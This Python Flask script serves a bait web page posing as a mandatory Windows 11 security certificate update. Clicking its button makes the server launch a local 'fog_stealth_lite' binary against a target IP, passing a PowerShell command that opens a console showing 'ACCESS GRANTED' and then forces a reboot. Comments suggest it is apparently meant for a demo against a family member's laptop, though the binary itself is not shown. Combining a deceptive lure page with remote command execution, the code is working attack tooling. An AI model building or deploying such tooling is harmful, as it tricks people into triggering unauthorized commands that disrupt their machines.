import sys
import os
from flask import Flask, render_template_string, jsonify
import subprocess

app = Flask(__name__)

# --- DYNAMIC IP CATCHER ---
if len(sys.argv) > 1:
    TARGET_IP = sys.argv[1]
else:
    TARGET_IP = "127.0.0.1"

# --- THE BAIT PAGE ---
HTML_PAGE = """
<!DOCTYPE html>
<html>
<head>
    <title>Network Authentication</title>
    <style>
        body { background: #0f0f0f; color: #ffffff; font-family: 'Segoe UI', sans-serif; text-align: center; padding: 100px; }
        .container { border: 1px solid #333; background: #1a1a1a; padding: 40px; border-radius: 12px; display: inline-block; }
        .btn { background: #0078d4; color: white; border: none; padding: 15px 35px; border-radius: 6px; cursor: pointer; font-weight: 600; }
        #status-box { margin-top: 30px; font-family: 'Consolas', monospace; color: #00ff00; font-size: 14px; text-align: left; }
    </style>
</head>
<body>
    <div class="container">
        <h1>Secure Access Portal</h1>
        <p>A mandatory security certificate update is required for Windows 11 devices.</p>
        <button class="btn" onclick="runExploit()">INSTALL CERTIFICATE</button>
        <div id="status-box"></div>
    </div>

    <script>
        function runExploit() {
            const log = document.getElementById('status-box');
            log.innerHTML = "> Initializing FOG Stealth Lite...<br>";
            fetch('/trigger_payload')
                .then(res => res.json())
                .then(data => {
                    log.innerHTML += "> Handshake complete. Applying patches...<br>";
                });
        }
    </script>
</body>
</html>
"""

@app.route('/')
def home():
    return render_template_string(HTML_PAGE)

@app.route('/trigger_payload')
def trigger():
    print(f"[!] Web Trigger Received! Targeting: {TARGET_IP}")
    
    # The Payload: Matrix green CMD + 15s Countdown + Reboot
    payload_cmd = (
        "powershell -Command \"start-process cmd -ArgumentList "
        "'/c color 02 & echo ACCESS GRANTED: NSA PREP PROJECT & "
        "echo REBOOTING IN 15 SECONDS... & timeout 15 & shutdown /r /t 0'\""
    )

    # --- THE OS ADAPTIVE HANDOFF ---
    if os.name == 'nt':
        # Windows Path (For your programming PC)
        binary = "fog_stealth_lite.exe"
    else:
        # Linux Path (For your May 25th Demo)
        binary = "./fog_stealth_lite"

    print(f"[*] Executing {binary} against {TARGET_IP}...")

    try:
        # Launch the C++ binary with the IP and the Payload string
        subprocess.Popen([binary, TARGET_IP, payload_cmd])
        return jsonify({"status": "success"})
    except Exception as e:
        print(f"[ERROR] Failed to launch binary: {e}")
        return jsonify({"status": "error", "message": str(e)})

if __name__ == '__main__':
    # host='0.0.0.0' makes it visible to your sister's laptop on the network
    app.run(host='0.0.0.0', port=80)